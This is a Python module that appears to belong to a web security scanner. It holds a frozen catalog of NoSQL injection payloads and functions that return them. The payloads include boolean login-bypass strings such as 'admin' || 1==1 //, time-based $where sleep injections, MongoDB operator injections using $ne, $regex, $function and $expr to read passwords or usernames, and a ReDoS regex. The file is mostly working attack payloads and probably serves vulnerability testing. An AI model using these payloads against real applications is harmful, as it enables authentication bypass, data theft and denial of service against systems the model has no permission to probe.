# -*- coding: utf-8 -*-
"""
Axiom-owned NoSQLi payload catalog (deterministic snapshot of
Aimy tools.payload_engine at waf_name=None).
Core detection logic is preserved; payload generation is the peripheral
input source that was contracted-adapted from live Aimy engine to an
Axiom-owned deterministic catalog.
Invariant: no network I/O lives in this module -- it is a pure data catalog.
"""
from __future__ import annotations

from typing import Dict, List, Optional


# ---------------------------------------------------------------------------
# Frozen NoSQLi payloads: (payload, extras). Aimy generate(...) waf_name=None (15 entries).
# ---------------------------------------------------------------------------
_NOSQLI_BOOL_FROZEN = [
    ("' || '1'=='1' /*", {}),  # payload, extras
    ("' || 1==1 //", {}),  # payload, extras
    ('" || "1"=="1" //', {}),  # payload, extras
    ("' && this.cred == '' //", {}),  # payload, extras
    ("admin' || 1==1 //", {}),  # payload, extras
    ("admin' --", {}),  # payload, extras
    ('"; return true; //', {}),  # payload, extras
    ("' || 1==1 || '", {}),  # payload, extras
    ("' || 1==1", {}),  # payload, extras
    ("' && 1==1 //", {}),  # payload, extras
    ("' && 1==2 //", {}),  # payload, extras
    ("' || '1'=='1' //", {}),  # payload, extras
    ("' || 1==1 //", {}),  # payload, extras
    ("admin' || '1'=='1' //", {}),  # payload, extras
    ("' && this.password.match(/.*/) //", {}),  # payload, extras
]  # type: List[Tuple[str, dict]]


# ---------------------------------------------------------------------------
# Frozen NoSQLi payloads: (payload, extras). Aimy generate(...) waf_name=None (6 entries).
# ---------------------------------------------------------------------------
_NOSQLI_WHERETIME_FROZEN = [
    ("'; if (1==1) { sleep(3000); } //", {'threshold': 2.5}),  # payload, extras
    ("'; sleep(3000); //", {'threshold': 2.5}),  # payload, extras
    ("' || sleep(3000) || '", {'threshold': 2.5}),  # payload, extras
    ("'; db.sleep(3000); //", {'threshold': 2.5}),  # payload, extras
    ("' || 1==1 || sleep(3000) || '", {'threshold': 2.5}),  # payload, extras
    ("'; if (1==1) { sleep(3000); } //", {'threshold': 2.5}),  # payload, extras
]  # type: List[Tuple[str, dict]]


# ---------------------------------------------------------------------------
# Frozen NoSQLi payloads: (payload, extras). Aimy generate(...) waf_name=None (27 entries).
# ---------------------------------------------------------------------------
_NOSQLI_JSON_FROZEN = [
    ('{"$ne": ""}', {'type': 'json'}),  # payload, extras
    ('{"$gt": ""}', {'type': 'json'}),  # payload, extras
    ('{"$regex": ".*"}', {'type': 'json'}),  # payload, extras
    ('{"$where": "1==1"}', {'type': 'json'}),  # payload, extras
    ('{"$where": "this.cred == \'\'"}', {'type': 'json'}),  # payload, extras
    ('{"$or": [{"x": 1}, {"y": 1}]}', {'type': 'json'}),  # payload, extras
    ('{"$and": [{"x": {"$ne": 1}}, {"y": 1}]}', {'type': 'json'}),  # payload, extras
    ('{"$in": [""]}', {'type': 'json'}),  # payload, extras
    ('{"$nin": [""]}', {'type': 'json'}),  # payload, extras
    ('{"$exists": true}', {'type': 'json'}),  # payload, extras
    ('{"$ne": null}', {'type': 'json'}),  # payload, extras
    ('{"$regex": "^.*$"}', {'type': 'json'}),  # payload, extras
    ('{"$regex": "^(?=.*a)(?=.*b).*$"}', {'type': 'json'}),  # payload, extras
    ('{"$where": "sleep(5000)"}', {'type': 'json_time'}),  # payload, extras
    ('{"$function": {"body": "return true;", "args": []}}', {'type': 'json'}),  # payload, extras
    ('{"$expr": {"$eq": ["1", "$$ROOT.password"]}}', {'type': 'json'}),  # payload, extras
    ('{"$expr": {"$gt": [1, 0]}}', {'type': 'json'}),  # payload, extras
    ('{"$expr": {"$ne": ["", "$$ROOT.username"]}}', {'type': 'json'}),  # payload, extras
    ('{"$text": {"$search": "admin"}}', {'type': 'json'}),  # payload, extras
    ('{"$jsonSchema": {"required": ["__proto__"]}}', {'type': 'json'}),  # payload, extras
    ('{"$where": "sleep(5000)"}', {'type': 'json_time'}),  # payload, extras
    ('{"$regex": "^(?=.*a)(?=.*b)(?=.*c)(?=.*d)(?=.*e)(?=.*f)(?=.*g)(?=.*h)(?=.*i)(?=.*j).*$"}', {'type': 'redos'}),  # payload, extras
    ('{"$ne": null}', {'type': 'json'}),  # payload, extras
    ('{"$in": [""]}', {'type': 'json'}),  # payload, extras
    ('{"$exists": true}', {'type': 'json'}),  # payload, extras
    ('{"$or": [{"a": {"$ne": 1}}, {"b": 1}]}', {'type': 'json'}),  # payload, extras
    ('{"$and": [{"a": {"$ne": 1}}, {"b": 1}]}', {'type': 'json'}),  # payload, extras
]  # type: List[Tuple[str, dict]]


# ---------------------------------------------------------------------------
# Frozen NoSQLi payloads: (payload, extras). Aimy generate(...) waf_name=None (0 entries).
# ---------------------------------------------------------------------------
_NOSQLI_REGEX_FROZEN = [

]  # type: List[Tuple[str, dict]]

def generate_nosqli_boolean(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic NoSQLi payloads. Aimy generate(...) waf_name=None (15 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _NOSQLI_BOOL_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


def generate_nosqli_where_time(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic NoSQLi payloads. Aimy generate(...) waf_name=None (6 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _NOSQLI_WHERETIME_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


def generate_nosqli_json(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic NoSQLi payloads. Aimy generate(...) waf_name=None (27 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _NOSQLI_JSON_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


def generate_nosqli_regex(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic NoSQLi payloads. Aimy generate(...) waf_name=None (0 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _NOSQLI_REGEX_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


